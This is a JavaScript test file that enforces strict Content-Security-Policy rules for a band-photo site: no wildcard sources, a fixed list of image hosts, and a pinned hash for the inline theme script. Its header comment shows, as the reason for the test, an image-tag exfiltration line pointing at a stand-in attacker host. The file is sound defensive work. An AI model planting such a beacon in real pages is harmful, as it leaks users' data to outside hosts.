// Guard (#1583): no document CSP in _headers may allow a whole scheme or every
// host. `img-src ... https:` let an image load from ANY HTTPS host, so an
// injection could leak data in a plain `<img src="https://attacker/?q=…">`, and
// ZAP's baseline flagged it as 10055 "CSP: Wildcard Directive" on every page.
//
// Images come from three places only: this site, the R2 photo host (band
// photos and posters, including Cloudflare resizing under /cdn-cgi/image/ on
// that same host), and data:/blob: URLs for the upload preview. A new image
// host is a deliberate addition to this test, never a return of `https:`.
//
// It also pins the inline theme-flash script's hash in EVERY policy's
// script-src: editing that script without regenerating the hash, or a policy
// without it (the embed's, until #1583), blocks it silently in the browser.
// Vite leaves the inline script byte-for-byte, so the source hash is the
// built one.
import { describe, expect, it } from "vitest";
import { createHash } from "node:crypto";
import { readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";

const FRONTEND = join(dirname(fileURLToPath(import.meta.url)), "..", "..", "frontend");
const HEADERS_FILE = join(FRONTEND, "public", "_headers");
const IMG_SRC = ["'self'", "data:", "blob:", "https://band-photos.settimes.ca"];
// The embed exists to be framed by other sites, so its frame-ancestors is `*`.
const ALLOWED_WILDCARDS = new Set(["/embed/* frame-ancestors"]);

function documentPolicies() {
  const policies = [];
  let path = null;
  for (const line of readFileSync(HEADERS_FILE, "utf8").split("\n")) {
    if (/^\S/.test(line) && !line.startsWith("#")) path = line.trim();
    const match = line.match(/^\s+Content-Security-Policy:\s*(.+)$/);
    if (match) {
      const directives = match[1]
        .split(";")
        .map((d) => d.trim().split(/\s+/))
        .filter((d) => d[0]);
      policies.push({ path, directives: new Map(directives.map(([name, ...sources]) => [name, sources])) });
    }
  }
  return policies;
}

describe("_headers document CSPs (#1583)", () => {
  const policies = documentPolicies();

  it("finds the site-wide and embed policies", () => {
    expect(policies.map((p) => p.path)).toEqual(["/*", "/embed/*"]);
  });

  it("allow no bare scheme or * source, outside the embed's frame-ancestors", () => {
    const wide = [];
    for (const { path, directives } of policies) {
      for (const [name, sources] of directives) {
        for (const source of sources) {
          const isWide = source === "*" || /^(https?|wss?):$/.test(source);
          if (isWide && !ALLOWED_WILDCARDS.has(`${path} ${name}`)) wide.push(`${path} ${name} ${source}`);
        }
      }
    }
    expect(wide).toEqual([]);
  });

  it("load images only from the site, the photo host, and data:/blob: previews", () => {
    for (const { directives } of policies) expect(directives.get("img-src")).toEqual(IMG_SRC);
  });

  it("allow the inline theme script by its current hash", () => {
    const html = readFileSync(join(FRONTEND, "index.html"), "utf8");
    // The bytes between the literal tags are what the browser hashes, and the
    // only attribute-less <script> in the file is the theme script.
    const inline = html
      .split("<script>")
      .slice(1)
      .map((part) => part.slice(0, part.indexOf("</script>")));
    expect(inline).toHaveLength(1);
    const hash = `'sha256-${createHash("sha256").update(inline[0]).digest("base64")}'`;
    for (const { directives } of policies) expect(directives.get("script-src")).toContain(hash);
  });
});
